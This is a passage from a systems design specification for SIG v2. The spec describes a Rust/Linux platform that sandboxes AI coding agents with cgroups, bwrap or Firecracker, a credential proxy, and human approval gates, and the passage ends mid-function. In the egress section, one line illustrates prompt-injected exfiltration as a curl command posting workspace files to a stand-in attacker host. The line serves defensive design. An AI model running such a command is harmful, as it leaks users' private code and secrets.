# SIG v2: Brutalist Rust & Linux Systems Architecture (`sigd`, `sig-runner`, `keygate`, `landd`)

> **Lane 8 Systems Specification (`Gemini 4 Carbon` — Pure Systems Engineering Edition)**
> **Date:** `2026-11-23` · **Scope:** Production Rust/Linux Architecture for `SIG v2`
> **Design Posture:** Zero academic formalism, zero speculative governance layers, zero microservice sprawl. Every subsystem below maps directly to Linux kernel primitives (`clone3`, `CLONE_INTO_CGROUP`, `prctl(PR_SET_PDEATHSIG)`, `cgroup.kill`, `bwrap` namespaces, `AF_UNIX` / `AF_VSOCK`), bare Git object plumbing (`git cat-file --batch`, `git merge-tree --write-tree`), plain SQL (`SQLite WAL` / `Postgres 16`), seekable Zstd byte streams, and existing Rust crates (`keygate`, `landd`, `cv`).

---

## 0. What Killed `SIG v1` and the Exact Systems Cut for `SIG v2`

`SIG v1` collapsed under operational self-inflicted complexity rather than hard computer science problems:
- **Control Plane Sprawl:** `18–31`-hop Deno Edge Function chains, idle Hatchet workers burning `~80%` of RDS CPU, `15` global `pg_advisory_xact_lock`s serializing unrelated tenants, and `16` unfiltered Supabase `postgres_changes` listeners polling `5,000`-row tables.
- **Working-Tree & Merge Chaos:** `678` mutable NTFS Git worktrees on a desktop machine, a single-slot `HOT-WRITER.lock` script taking `65 minutes` per land (`58.9%` failure rate), and `683` `readFileSync` regex tests passing while `:5173` rendered blank pages.
- **Log & Secret Pathologies:** Writing every streamed LLM token into SQL / `localStorage` (`171.5×` JSONL state amplification), dumping `4 MiB` `Y.Doc` blobs into `pg_toast` every `800 ms`, exposing raw provider API keys in worker process environments, and leaking `6.69s` of orphan frontier API calls after worker cancellation.

### `SIG v2` Process & Crate Topology (`~26,000 LOC` Total Rust)

Everything `SIG` needs runs as **four tight Rust binaries** compiled from one Cargo workspace:

| Binary / Crate | OS User | Exact Responsibility | Dependencies |
| :--- | :--- | :--- | :--- |
| **`sigd`** (`crates/sigd`) | `sigd` | HTTP/2 + WebSocket server (`axum`), `/app` static SPA host, Smart Git HTTP server over isolated bare repos, plain SQL state (`SQLite` local / `PG16` cloud), in-RAM WebSocket delta hub, and `StreamStore` seekable `.zst` log writer/reader. | `axum`, `tokio`, `sqlx` / `rusqlite`, `zstd`, `blake3` |
| **`keygate`** (`crates/keygate-*`) | `keygate` | Separate-UID credential custody (`0700` state dir, `PR_SET_DUMPABLE=0`). Holds `ChaCha20Poly1305`-sealed LLM & GitHub/Linear secrets; verifies `MacaroonV1` caps (`kgm_`); enforces `micro_usd` spend ceilings & `EchoGuard` secret scrubbing. | Existing `~/dev/keygate` (`14k LOC`) |
| **`sig-runnerd`** (`crates/sig-runner`) | `sig-runner` | Pulls leased runs from `sigd`; spawns coding harnesses (`claude`, `codex`, `agy`) inside cgroup v2 + `bwrap` (or `Firecracker` microVMs) with `--unshare-net` UDS-to-`keygate` egress, `PR_SET_PDEATHSIG`, and dirty-tree crash snapshots. | `libc`, `rustix`, `tokio`, `bwrap` / `firecracker` |
| **`landd`** (`crates/landd-*`) | `sigd` / `landd` | Per-repo speculative batch merge queue (`git merge-tree --write-tree`), automatic culprit bisection, `bwrap`-isolated execution of real repo test commands, and `--force-with-lease` CAS branch advancement. | Existing `~/dev/landd` (`19k LOC`, `flock` Drop race fixed) |
| **`sig` CLI** (`crates/sig-cli`) | Developer | Solo `sig up` launcher, `sig attach` BYO local harness streamer (`claude` / `codex` / `agy` on laptop), `sig submit`, and `<=10`-tool MCP bridge. | `clap`, `tokio-tungstenite`, `notify` |

```mermaid
flowchart LR
  subgraph Clients["Browsers & Developer Laptops"]
    Web["Web UI (/app)\nTasks, Live Runs, Diffs, Approvals\n(rAF batched WS, 0 polling)"]
    Attach["BYO Local Harness (sig attach)\nclaude / codex / agy on Mac/Linux\n(Tails JSONL + pushes git refs)"]
  end

  subgraph CoreHost["Control Plane Host (Solo Binary or Cloud Node)"]
    Sigd["sigd (UID: sigd)\nAxum REST + WS Hub + Smart Git HTTP\n+ Seekable Zstd StreamStore"]
    BareGit[("Bare Git Repos\nrepos/{ws_id}/{repo_id}.git\n(cat-file --batch, 0 worktrees)")]
    DB[("Plain SQL State\nSQLite WAL (Solo) or PG16 (Cloud)\n9 Tables, BIGINT micro_usd")]
    KG["keygate (UID: keygate)\nChaCha20 Master Key + MacaroonV1\n+ 64KiB EchoGuard Proxy"]
    Land["landd Merge Queue\ngit merge-tree Batch + Bisect\n+ bwrap Real Test Runner"]
  end

  subgraph Fleet["Linux Runner Fleet (Mesh Nodes / Cloud Hosts)"]
    Runner["sig-runnerd (UID: sig-runner)\ncgroup v2 + PR_SET_PDEATHSIG\nbwrap (--unshare-net) or Firecracker\nRuns: claude / codex / agy"]
  end

  Web <-->|"HTTPS + WSS /v1/ws"| Sigd
  Attach <-->|"WSS Stream + Smart Git HTTP"| Sigd
  Sigd <--> DB & BareGit
  Sigd <-->|"UDS Control"| KG & Land
  Land <-->|"merge-tree / CAS update-ref"| BareGit
  Runner <-->|"WSS / UDS Run Lease & Logs"| Sigd
  Runner -->|"kgm_ Macaroon via UDS Bridge"| KG
  Runner -->|"git push refs/sig/runs/*"| BareGit
```

---

## 1. `sigd`: Bare Git Hosting, Plain SQL Schema, and Zero-Polling WebSocket Hub

### 1.1 Disk Layout & Bare Git Repository Engine (`0` Server Worktrees)

`SIG v1` checked out hundreds of full working trees, causing constant `index.lock` collisions, disk exhaustion, and slow `git status` scans. `sigd` **never checks out a working tree**. Every repository is stored as an isolated bare Git directory on local NVMe:

```text
/var/lib/sigd/                       # (or ~/.local/share/sig/ in solo laptop mode; 0700 uid=sigd)
├── sigd.lock                        # Exclusive flock(LOCK_EX | LOCK_NB), O_NOFOLLOW
├── db/
│   └── sig.sqlite                   # Solo mode: SQLite 3.47 WAL (synchronous=NORMAL)
├── streams/
│   └── <ws_id>/<run_id>.{zst,idx}   # Seekable Zstd log chunks + 24-byte binary frame index
└── repos/
    └── <ws_id>/<repo_id>.git/       # Bare Git repository (git init --bare)
        ├── objects/                 # Shared via alternates for local runners
        ├── hooks/pre-receive        # Compiled Rust binary `sig-git-hook` (enforces ref ACLs)
        └── refs/
            ├── heads/main           # Protected: ONLY landd CAS or audited owner override
            ├── remotes/github/*     # Mirrored upstream refs via keygate GitHub App token
            └── sig/
                ├── runs/<run_id>/base   # Immutable commit SHA leased at run start
                ├── runs/<run_id>/head   # Clean commits pushed by runner / sig attach
                ├── runs/<run_id>/dirty  # Crash/timeout tree snapshot (0 lost uncommitted work)
                └── land/<entry_id>      # Ephemeral merge-train candidate ref
```

#### Bare-Repo Operations Inside `sigd`
1. **Warm `git cat-file --batch` Pool:** Each active repo keeps 2 long-lived `git --git-dir=<path> cat-file --batch` child processes wired over stdin/stdout pipes. Reading file blobs or directory trees at any commit SHA takes **`0.2–0.8 ms`** without spawning a process.
2. **Instant Immutable Diffs (`GET /v1/repos/:id/diff?base=<sha>&head=<sha>`):** Executes `git --git-dir=<path> diff-tree -p -M --no-ext-diff <base> <head>` streaming directly into an HTTP chunked response with `Cache-Control: private, max-age=31536000, immutable` (keyed by exact 40-hex SHAs).
3. **Hard Ref Enforcement (`hooks/pre-receive`):** When a runner pushes over Smart Git HTTP (`/git/<ws>/<repo>.git/git-receive-pack`), `sigd` passes `SIG_PUSH_PRINCIPAL` (`run:<run_id>` or `landd` or `user:<user_id>`) to `sig-git-hook`:
   - `run:<run_id>` is permitted **strictly** to update `refs/sig/runs/<run_id>/head` and `refs/sig/runs/<run_id>/dirty`. Any attempt by an agent harness to push `refs/heads/*`, `refs/tags/*`, or another run's namespace exits `1` (`remote: error: ref outside run namespace`).
   - `refs/heads/<default_branch>` accepts updates **only** from `landd` (carrying a verified `land_queue` lease ID) or an explicit `owner` emergency push logged to `audit_events`.

---

### 1.2 Plain SQL Schema (SQLite WAL & Postgres 16 Compatible)

All monetary columns use plain `BIGINT` **`micro_usd`** ($10^{-6}\text{ USD}$, matching `keygate`'s `MaxSpendMicroUsd` natively; `i64::MAX` = `$9.22 trillion`, exact integer arithmetic in SQLite, Postgres, and Rust). Every mutable operational row carries a monotonically increasing per-workspace `updated_seq BIGINT` so clients sync deltas cleanly with **zero database polling and zero `pg_advisory_xact_lock`s**:

```sql
-- Works identically on PostgreSQL 16 and SQLite 3.47 (UUID stored as TEXT/UUID, timestamps as INT8 unix_ms or TIMESTAMPTZ)

CREATE TABLE workspaces (
    id                  TEXT PRIMARY KEY,
    slug                TEXT NOT NULL UNIQUE,
    name                TEXT NOT NULL,
    last_seq            BIGINT NOT NULL DEFAULT 0, -- Incremented atomically on every state change in workspace
    created_at_ms       BIGINT NOT NULL
);

CREATE TABLE workspace_members (
    workspace_id        TEXT NOT NULL REFERENCES workspaces(id) ON DELETE CASCADE,
    user_id             TEXT NOT NULL,
    role                TEXT NOT NULL CHECK (role IN ('owner', 'member', 'viewer')),
    ed25519_pubkey_hex  TEXT,
    created_at_ms       BIGINT NOT NULL,
    PRIMARY KEY (workspace_id, user_id)
);

CREATE TABLE repos (
    id                  TEXT PRIMARY KEY,
    workspace_id        TEXT NOT NULL REFERENCES workspaces(id) ON DELETE CASCADE,
    slug                TEXT NOT NULL,
    default_branch      TEXT NOT NULL DEFAULT 'main',
    github_install_id   BIGINT,
    github_full_name    TEXT,              -- e.g. 'org/repo' if mirrored with GitHub
    bare_rel_path       TEXT NOT NULL,     -- 'repos/<ws_id>/<repo_id>.git'
    test_cmd            TEXT NOT NULL,     -- e.g. 'cargo test --workspace' or 'pnpm test:affected'
    network_mode        TEXT NOT NULL DEFAULT 'keygate_only'
                        CHECK (network_mode IN ('keygate_only', 'allowlist_proxy')),
    allowed_hosts_json  TEXT NOT NULL DEFAULT '[]',
    memory_max_bytes    BIGINT NOT NULL DEFAULT 8589934592, -- 8 GiB default cgroup cap
    cpus_quota_pct      INTEGER NOT NULL DEFAULT 400,       -- 4 cores default cgroup cap
    timeout_secs        INTEGER NOT NULL DEFAULT 1800,
    updated_seq         BIGINT NOT NULL,
    UNIQUE (workspace_id, slug)
);

CREATE TABLE tasks (
    id                  TEXT PRIMARY KEY,
    workspace_id        TEXT NOT NULL REFERENCES workspaces(id) ON DELETE CASCADE,
    repo_id             TEXT REFERENCES repos(id) ON DELETE SET NULL,
    external_ref        TEXT,              -- e.g. Linear 'ENG-142' or GitHub '#88'
    title               TEXT NOT NULL,
    description         TEXT NOT NULL DEFAULT '',
    status              TEXT NOT NULL CHECK (status IN ('todo', 'in_progress', 'in_review', 'done', 'canceled')),
    holder_seat         TEXT,
    lease_fence         BIGINT NOT NULL DEFAULT 0, -- Monotonic fencing token; increments on every claim
    lease_expires_ms    BIGINT,                    -- Lease expiry releases holder_seat; NEVER marks task done/canceled!
    created_by          TEXT NOT NULL,
    created_at_ms       BIGINT NOT NULL,
    updated_seq         BIGINT NOT NULL
);
CREATE INDEX idx_tasks_ws_seq ON tasks (workspace_id, updated_seq);

CREATE TABLE runs (
    id                  TEXT PRIMARY KEY,
    workspace_id        TEXT NOT NULL REFERENCES workspaces(id) ON DELETE CASCADE,
    repo_id             TEXT NOT NULL REFERENCES repos(id) ON DELETE RESTRICT,
    task_id             TEXT REFERENCES tasks(id) ON DELETE SET NULL,
    runner_kind         TEXT NOT NULL CHECK (runner_kind IN ('bwrap', 'firecracker', 'attached_local')),
    harness             TEXT NOT NULL CHECK (harness IN ('claude', 'codex', 'agy', 'custom_cmd')),
    model_id            TEXT NOT NULL,
    prompt              TEXT NOT NULL,
    status              TEXT NOT NULL CHECK (status IN (
                            'queued', 'leased', 'running', 'parked_approval',
                            'succeeded', 'failed', 'canceled', 'timed_out'
                        )),
    attempt_fence       BIGINT NOT NULL DEFAULT 0, -- Rejects zombie runner reports if run is re-queued
    runner_node_id      TEXT,
    keygate_seat        TEXT NOT NULL,
    macaroon_id         TEXT,
    base_sha            TEXT NOT NULL,
    head_sha            TEXT,
    dirty_sha           TEXT,                      -- Captured by sig-runnerd on kill/timeout/crash
    exit_code           INTEGER,
    peak_rss_bytes      BIGINT,
    cpu_time_ms         BIGINT,
    budget_micro_usd    BIGINT NOT NULL CHECK (budget_micro_usd >= 0),
    spent_micro_usd     BIGINT NOT NULL DEFAULT 0 CHECK (spent_micro_usd >= 0),
    stream_events       BIGINT NOT NULL DEFAULT 0,
    stream_zst_bytes    BIGINT NOT NULL DEFAULT 0,
    heartbeat_at_ms     BIGINT,
    started_at_ms       BIGINT,
    finished_at_ms      BIGINT,
    created_at_ms       BIGINT NOT NULL,
    updated_seq         BIGINT NOT NULL
);
CREATE INDEX idx_runs_ws_seq    ON runs (workspace_id, updated_seq);
CREATE INDEX idx_runs_dispatch  ON runs (status, created_at_ms) WHERE status = 'queued';

CREATE TABLE approvals (
    id                  TEXT PRIMARY KEY,
    workspace_id        TEXT NOT NULL REFERENCES workspaces(id) ON DELETE CASCADE,
    run_id              TEXT REFERENCES runs(id) ON DELETE SET NULL,
    task_id             TEXT REFERENCES tasks(id) ON DELETE SET NULL,
    action_kind         TEXT NOT NULL CHECK (action_kind IN (
                            'external_api_write', 'budget_increase', 'protected_branch_override', 'deploy'
                        )),
    status              TEXT NOT NULL CHECK (status IN ('pending', 'approved', 'rejected', 'expired')),
    summary             TEXT NOT NULL,
    target_service      TEXT NOT NULL,     -- e.g. 'github', 'linear', 'stripe'
    request_json        TEXT NOT NULL,     -- Exact HTTP method/path/body to execute on approval
    request_blake3      TEXT NOT NULL,     -- Decision binds this exact hash; payload cannot mutate post-approval
    requested_by        TEXT NOT NULL,
    decided_by_user_id  TEXT,              -- MUST be a human workspace_members(role IN ('owner','member'))
    decision_note       TEXT,
    created_at_ms       BIGINT NOT NULL,
    decided_at_ms       BIGINT,
    updated_seq         BIGINT NOT NULL
);
CREATE INDEX idx_approvals_ws_seq ON approvals (workspace_id, updated_seq);

CREATE TABLE spend_grants (
    id                  TEXT PRIMARY KEY,
    workspace_id        TEXT NOT NULL REFERENCES workspaces(id) ON DELETE CASCADE,
    name                TEXT NOT NULL,
    ceiling_micro_usd   BIGINT NOT NULL CHECK (ceiling_micro_usd >= 0),
    reserved_micro_usd  BIGINT NOT NULL DEFAULT 0 CHECK (reserved_micro_usd >= 0),
    settled_micro_usd   BIGINT NOT NULL DEFAULT 0 CHECK (settled_micro_usd >= 0),
    CHECK (reserved_micro_usd + settled_micro_usd <= ceiling_micro_usd)
);

CREATE TABLE ledger_entries (
    id                  TEXT PRIMARY KEY,
    workspace_id        TEXT NOT NULL REFERENCES workspaces(id) ON DELETE CASCADE,
    book                TEXT NOT NULL CHECK (book IN ('compute', 'financial')),
    idempotency_key     TEXT NOT NULL,
    source_kind         TEXT NOT NULL,     -- 'run_settlement', 'stripe_topup', 'external_invoice'
    source_id           TEXT NOT NULL,
    created_at_ms       BIGINT NOT NULL,
    UNIQUE (workspace_id, idempotency_key)
);

CREATE TABLE ledger_lines (
    entry_id            TEXT NOT NULL REFERENCES ledger_entries(id) ON DELETE RESTRICT,
    line_no             INTEGER NOT NULL,
    account_code        INTEGER NOT NULL,  -- 1000=cash/prepaid, 2000=payable, 5000=llm_compute, 5100=runner_compute
    signed_micro_usd    BIGINT NOT NULL CHECK (signed_micro_usd <> 0), -- >0 debit, <0 credit; tx verifies SUM == 0
    PRIMARY KEY (entry_id, line_no)
);

CREATE TABLE land_queue (
    id                  TEXT PRIMARY KEY,
    workspace_id        TEXT NOT NULL REFERENCES workspaces(id) ON DELETE CASCADE,
    repo_id             TEXT NOT NULL REFERENCES repos(id) ON DELETE CASCADE,
    run_id              TEXT REFERENCES runs(id) ON DELETE SET NULL,
    target_branch       TEXT NOT NULL,
    candidate_sha       TEXT NOT NULL,
    base_sha            TEXT,
    merged_sha          TEXT,
    status              TEXT NOT NULL CHECK (status IN (
                            'queued', 'testing', 'landed', 'conflicted', 'test_failed', 'canceled'
                        )),
    conflict_files_json TEXT,
    test_log_run_id     TEXT,
    enqueued_at_ms      BIGINT NOT NULL,
    finished_at_ms      BIGINT,
    updated_seq         BIGINT NOT NULL
);
CREATE INDEX idx_land_ws_seq   ON land_queue (workspace_id, updated_seq);
CREATE INDEX idx_land_repo_q   ON land_queue (repo_id, target_branch, enqueued_at_ms) WHERE status = 'queued';
```

### 1.3 In-Memory WebSocket Hub & Gap-Free Catch-Up (`crates/sigd/src/ws_hub.rs`)

To keep room sync `<5 ms` with zero polling:
1. Each active `workspace_id` has a `WorkspaceHub` in a `DashMap<WorkspaceId, Arc<WorkspaceHub>>` holding `broadcast::Sender<Bytes>` (`4,096` slots) and ephemeral `RwLock<HashMap<ConnId, PresenceState>>` (active viewports/cursors—never written to SQL).
2. **Race-Free Subscription Order:** When a client opens `GET /v1/ws?workspace_id=<ws>&since_seq=<N>`:
   - **Step 1:** Subscribe `rx = hub.tx.subscribe()` *before* querying SQL.
   - **Step 2:** Query `tasks`, `runs`, `approvals`, `land_queue` `WHERE workspace_id = ? AND updated_seq > N ORDER BY updated_seq ASC` (`<3 ms` via `idx_*_ws_seq`), recording `high_water_seq`.
   - **Step 3:** Send the catch-up batch, then forward live frames from `rx`, dropping any buffered broadcast frame with `frame.seq <= high_water_seq`.
   - **Step 4 (Slow Consumer Handling):** If a backgrounded browser tab lags `> 4,096` events (`RecvError::Lagged`), `sigd` does *not* disconnect or OOM-buffer; it runs Step 2 again from `client_last_acked_seq` and resumes streaming seamlessly.

---

## 2. Bulletproof Execution: `bwrap` / Firecracker, `keygate`, and `sig attach`

### 2.1 Linux Sandbox Supervisor (`sig-runnerd`) — Exact Syscall Sequence

Every managed run executes inside a dedicated cgroup v2 scope, a rootless `bwrap` namespace (or Firecracker microVM), an isolated network namespace with zero default route, and a race-free parent-death signal:

```rust
//! crates/sig-runner/src/spawn_linux.rs
use std::fs;
use std::io;
use std::os::unix::io::AsRawFd;
use std::os::unix::process::CommandExt;
use std::path::{Path, PathBuf};
use std::process::{Child, Command, Stdio};

pub struct SandboxSpec<'a> {
    pub run_id: &'a str,
    pub worktree_dir: &'a Path,      // Writable overlay / CoW checkout for this run
    pub git_objects_ro: &'a Path,    // Host bare repo objects/ mounted read-only for git alternates
    pub keygate_uds: &'a Path,       // Per-run UDS bridged into container loopback :4100
    pub macaroon: &'a str,           // Attenuated kgm_... token (spend- & deadline-capped)
    pub memory_max_bytes: u64,
    pub cpus_quota_pct: u32,         // e.g. 400 => "400000 100000"
    pub pids_max: u32,               // e.g. 512
    pub argv: &'a [String],          // Inside-sandbox shim + harness command
}

pub struct RunningSandbox {
    pub child: Child,
    pub cgroup_dir: PathBuf,
}

impl RunningSandbox {
    /// Atomic kernel-level kill of the entire cgroup tree (catches double-forked grandchildren!)
    /// MUST be called BEFORE closing SDK/PTY pipes so harnesses cannot fire 5s disconnect calls.
    pub fn kill_tree_now(&self) -> io::Result<(u64, u64)> {
        let _ = fs::write(self.cgroup_dir.join("cgroup.kill"), b"1\n");
        let peak_rss = fs::read_to_string(self.cgroup_dir.join("memory.peak"))
            .ok()
            .and_then(|s| s.trim().parse::<u64>().ok())
            .unwrap_or(0);
        let cpu_usec = fs::read_to_string(self.cgroup_dir.join("cpu.stat"))
            .unwrap_or_default()
            .lines()
            .find_map(|l| l.strip_prefix("usage_usec ")?.trim().parse::<u64>().ok())
            .unwrap_or(0);
        Ok((peak_rss, cpu_usec / 1_000))
    }
}

pub fn spawn_bwrap_sandbox(spec: &SandboxSpec<'_>) -> io::Result<RunningSandbox> {
    // 1. Provision dedicated cgroup v2 leaf scope under /sys/fs/cgroup/sig-runs.slice
    let cg = PathBuf::from(format!("/sys/fs/cgroup/sig-runs.slice/run-{}.scope", spec.run_id));
    fs::create_dir_all(&cg)?;
    fs::write(cg.join("memory.max"), format!("{}\n", spec.memory_max_bytes))?;
    fs::write(cg.join("memory.swap.max"), "0\n")?; // Never thrash host swap; OOM-kill cleanly
    fs::write(cg.join("pids.max"), format!("{}\n", spec.pids_max))?;
    fs::write(cg.join("cpu.max"), format!("{} 100000\n", u64::from(spec.cpus_quota_pct) * 1_000))?;
    fs::write(cg.join("cpu.weight"), "50\n")?;     // Below sigd/sig-runnerd control weight (500)

    let cg_procs_file = fs::OpenOptions::new().write(true).open(cg.join("cgroup.procs"))?;
    let cg_procs_fd = cg_procs_file.as_raw_fd();
    let expected_ppid = unsafe { libc::getpid() };

    // 2. Construct rootless bwrap invocation with --unshare-net (empty network namespace!)
    let mut cmd = Command::new("bwrap");
    cmd.env_clear()
        .args([
            "--unshare-user", "--unshare-pid", "--unshare-net",
            "--unshare-ipc", "--unshare-uts", "--die-with-parent",
            "--new-session",
            "--ro-bind", "/usr", "/usr",
            "--ro-bind", "/bin", "/bin",
            "--ro-bind", "/lib", "/lib",
            "--ro-bind-try", "/lib64", "/lib64",
            "--ro-bind", "/etc/ssl/certs", "/etc/ssl/certs",
            "--proc", "/proc",
            "--dev", "/dev",
            "--tmpfs", "/tmp",
            "--tmpfs", "/home/agent",
            "--bind", spec.worktree_dir.to_str().unwrap(), "/workspace",
            "--ro-bind", spec.git_objects_ro.to_str().unwrap(), "/repo-objects-ro",
            "--ro-bind", spec.keygate_uds.to_str().unwrap(), "/run/sig/keygate.sock",
            "--chdir", "/workspace",
            // Zero raw secrets: ONLY loopback proxy endpoints + attenuated Macaroon!
            "--setenv", "HOME", "/home/agent",
            "--setenv", "PATH", "/usr/local/bin:/usr/bin:/bin",
            "--setenv", "SIG_MACAROON", spec.macaroon,
            "--setenv", "ANTHROPIC_API_KEY", spec.macaroon,
            "--setenv", "OPENAI_API_KEY", spec.macaroon,
            "--setenv", "GEMINI_API_KEY", spec.macaroon,
            "--setenv", "ANTHROPIC_BASE_URL", "http://127.0.0.1:4100/v1/provider/anthropic",
            "--setenv", "OPENAI_BASE_URL", "http://127.0.0.1:4100/v1/provider/openai",
            "--",
            "/usr/local/bin/sig-inside-shim", // Brings up lo + 127.0.0.1:4100 -> /run/sig/keygate.sock, then execs argv
        ])
        .args(spec.argv)
        .stdin(Stdio::null())
        .stdout(Stdio::piped())
        .stderr(Stdio::piped());

    // 3. Race-free cgroup migration + PR_SET_PDEATHSIG(SIGKILL) before execve
    unsafe {
        cmd.pre_exec(move || {
            if libc::prctl(libc::PR_SET_PDEATHSIG, libc::SIGKILL) != 0 {
                return Err(io::Error::last_os_error());
            }
            // Close the fork()->prctl() TOCTOU window: if supervisor died mid-fork, exit now.
            if libc::getppid() != expected_ppid {
                libc::_exit(137);
            }
            let pid_str = b"0\n"; // "0" moves calling child into cgroup.procs before exec
            if libc::write(cg_procs_fd, pid_str.as_ptr().cast(), pid_str.len()) != pid_str.len() as isize {
                return Err(io::Error::last_os_error());
            }
            Ok(())
        });
    }

    let child = cmd.spawn()?;
    Ok(RunningSandbox { child, cgroup_dir: cg })
}
```

#### Crash-Safe Dirty Worktree Recovery & Network Egress Architecture
1. **Inside-Container Loopback Bridge (`sig-inside-shim`, `~180 LOC` Rust):**
   - Brings up `lo` (`127.0.0.1/8`) inside the isolated network namespace via `ioctl(SIOCSIFFLAGS, IFF_UP)`.
   - Spawns a lightweight async TCP-to-Unix-socket relay listening on `127.0.0.1:4100` and forwarding raw HTTP/1.1 streams to `/run/sig/keygate.sock`.
   - Because the container has **no `eth0` interface, no NAT, and no UDP/53 resolver**, prompt-injected exfiltration (`curl https://evil.tld -d @/workspace/...` or DNS tunneling) fails immediately with `ENETUNREACH`.
   - For repos configured with `network_mode = 'allowlist_proxy'`, `sig-inside-shim` sets `HTTPS_PROXY=http://127.0.0.1:4101` bridged to a host-side SNI/Host allowlist proxy in `sig-runnerd` that resolves DNS on the host, rejects private/link-local/metadata IPs (`10/8`, `172.16/12`, `192.168/16`, `127/8`, `169.254/16`, `fc00::/7`, `fe80::/10`), and allows `GET`/`HEAD` only to `repos.allowed_hosts_json`.
2. **Firecracker Parity (`runner_kind = 'firecracker'`):**
   - For untrusted multi-tenant SaaS workloads, `sig-runnerd` boots a Firecracker microVM from a warm memory snapshot (`<120 ms`) with no `tap` device attached (`0` L2/L3 network interfaces!). `sig-inside-shim` inside the guest relays `127.0.0.1:4100` over `AF_VSOCK` (`CID 2, port 4100`) to `keygate` on the host. Zero harness config changes.
3. **Guaranteed Dirty-Tree Snapshot on Every Exit Path:**
   - Whether the harness exits `0`, panics, hits `timeout_secs`, OOMs (`memory.events: oom_kill > 0`), or gets canceled by a human, `sig-runnerd` runs `cgroup.kill` *first*, then inspects `<worktree_dir>` from the host using a temporary `GIT_INDEX_FILE`:
     ```sh
     GIT_INDEX_FILE=/tmp/sig-snap-<run_id>.idx git --git-dir=<bare_repo> --work-tree=<worktree_dir> add -A
     TREE=$(GIT_INDEX_FILE=/tmp/sig-snap-<run_id>.idx git --git-dir=<bare_repo> write-tree)
     DIRTY_SHA=$(git --git-dir=<bare_repo> commit-tree "$TREE" -p "$HEAD_OR_BASE" -m "sig-dirty-snapshot:$RUN_ID")
     git --git-dir=<bare_repo> update-ref "refs/sig/runs/$RUN_ID/dirty" "$DIRTY_SHA"
     ```
   - Every uncommitted edit made before a timeout or crash is preserved permanently in `runs.dirty_sha` and viewable in `/app` diff inspector within `50 ms`.

---

### 2.2 `keygate` Credential Proxy & External Write Approval Flow

`keygate` runs as its own Linux user (`uid = keygate`, `state_dir = /var/lib/keygate` mode `0700`, `PR_SET_DUMPABLE = 0`, `RLIMIT_CORE = 0`). Neither `sig-runnerd` nor any agent container can read `/var/lib/keygate/master.key`.

```mermaid
sequenceDiagram
  autonumber
  participant H as "Harness Inside bwrap (claude / codex / agy)"
  participant Shim as "127.0.0.1:4100 -> UDS"
  participant KG as "keygate (UID: keygate)"
  participant Up as "Anthropic / OpenAI / GitHub"
  participant Sigd as "sigd (/v1/approvals)"
  participant User as "Human in /app"

  Note over Sigd,KG: Run Admission: sigd reserves budget_micro_usd & mints attenuated kgm_ Macaroon
  H->>Shim: POST /v1/provider/anthropic/v1/messages (Bearer kgm_...)
  Shim->>KG: Forward over /run/sig/keygate.sock
  KG->>KG: Verify Macaroon caveats + Monotonic Deadline + Worst-Case Cost Hold
  KG->>KG: Sync Begin record to journal.wal & audit.log
  KG->>Up: HTTPS POST (Injects real ChaCha20-unsealed API key)
  Up-->>KG: SSE Token Stream
  KG->>KG: 64KiB EchoGuard 16-byte sliding scrub (withholds accidental key echo)
  KG-->>H: Clean SSE Stream
  KG->>KG: Settle exact input/cache/output micro_usd in journal.wal

  Note over H,User: External Side-Effect Gate (e.g. GitHub Release, Stripe, Unscoped Linear Mutation)
  H->>Sigd: MCP tool `propose_external_action(service, method, path, body)`
  Sigd->>Sigd: Insert approvals(status='pending', request_blake3) + Park Run (0 CPU)
  Sigd-->>User: WS Push -> Approval Card in /app Inbox
  User->>Sigd: POST /v1/approvals/:id/decide { approved: true, request_blake3 }
  Sigd->>KG: Execute 1-shot service call with Idempotency-Key = approval_id
  KG->>Up: HTTPS Request
  Up-->>KG: Buffered Reply (retained in keygate Replayable journal)
  Sigd-->>H: Resume Run with Verified Action Receipt
```

### 2.3 BYO Local SDK & CLI Attachment (`sig attach`)

Developers often want to run `claude`, `codex`, or `agy` directly on their own laptop checkout while coordinating tasks, streaming live transcripts to their cofounder, and landing through `landd`:

```sh
# Attach a local Claude Code or Codex session to workspace 'sig', task 'SUP-4100':
sig attach --workspace sig --task SUP-4100 -- claude
```

1. **Lease & Handshake:** `sig attach` calls `POST /v1/runs/attach` (`runner_kind = 'attached_local'`), bumps `tasks.lease_fence`, records local `base_sha = $(git rev-parse HEAD)`, and opens a multiplexed outbound `WSS /v1/runner-ws` stream to `sigd` (works seamlessly behind NAT/firewalls with zero inbound ports).
2. **Zero-Overhead Transcript Tailing (`cv` Adapter):** Spawns the child harness in a local PTY (`openpty`) while watching the harness's structured session JSONL (`~/.claude/projects/.../*.jsonl`, `~/.codex/sessions/...`, `~/.gemini/antigravity-cli/...`) by inode + byte offset—parsing structured tool calls and token usage via `cv`'s codecs and streaming batched `NDJSON` log frames to `sigd` every `100 ms`.
3. **Clean Exit & `sig submit`:** Watches parent/child liveness (`kqueue` `EVFILT_PROC` on macOS, `PR_SET_PDEATHSIG` on Linux). When ready to land, `sig submit` pushes `HEAD` over Smart Git HTTP to `refs/sig/runs/<run_id>/head` and enqueues a `land_queue` row.

### 2.4 The Two Tiny Enforcement Binaries (`sig-inside-shim` & `sig-git-hook`)

Two `~120-LOC` standalone binaries close the network and Git privilege boundaries without iptables rules, root daemons, or shell wrappers:

```rust
//! crates/sig-inside-shim/src/main.rs
//! PID 1 inside `bwrap --unshare-net` (or guest agent in Firecracker).
//! Bridges `127.0.0.1:4100` TCP inside the isolated netns to `/run/sig/keygate.sock`
//! (or vsock CID 2:4100), then spawns the coding harness and forwards signals.

use std::os::unix::process::CommandExt;
use std::process::Command;
use tokio::io::copy_bidirectional;
use tokio::net::{TcpListener, UnixStream};

#[tokio::main(flavor = "current_thread")]
async fn main() -> std::io::Result<()> {
    bring_up_loopback()?; // ioctl(SIOCSIFFLAGS, IFF_UP) on "lo"
    let listener = TcpListener::bind("127.0.0.1:4100").await?;
    let argv: Vec<String> = std::env::args().skip(1).collect();
    let mut child = tokio::process::Command::new(&argv[0])
        .args(&argv[1..])
        .spawn()?;

    loop {
        tokio::select! {
            accept_res = listener.accept() => {
                if let Ok((mut tcp, _)) = accept_res {
                    tokio::spawn(async move {
                        if let Ok(mut uds) = UnixStream::connect("/run/sig/keygate.sock").await {
                            let _ = copy_bidirectional(&mut tcp, &mut uds).await;
                        }
                    });
                }
            }
            status = child.wait() => {
                std::process::exit(status?.code().unwrap_or(128));
            }
        }
    }
}

fn bring_up_loopback() -> std::io::Result<()> {
    unsafe {
        let fd = libc::socket(libc::AF_INET, libc::SOCK_DGRAM, 0);
        if fd < 0 { return Err(std::io::Error::last_os_error()); }
        let mut ifr: libc::ifreq = std::mem::zeroed();
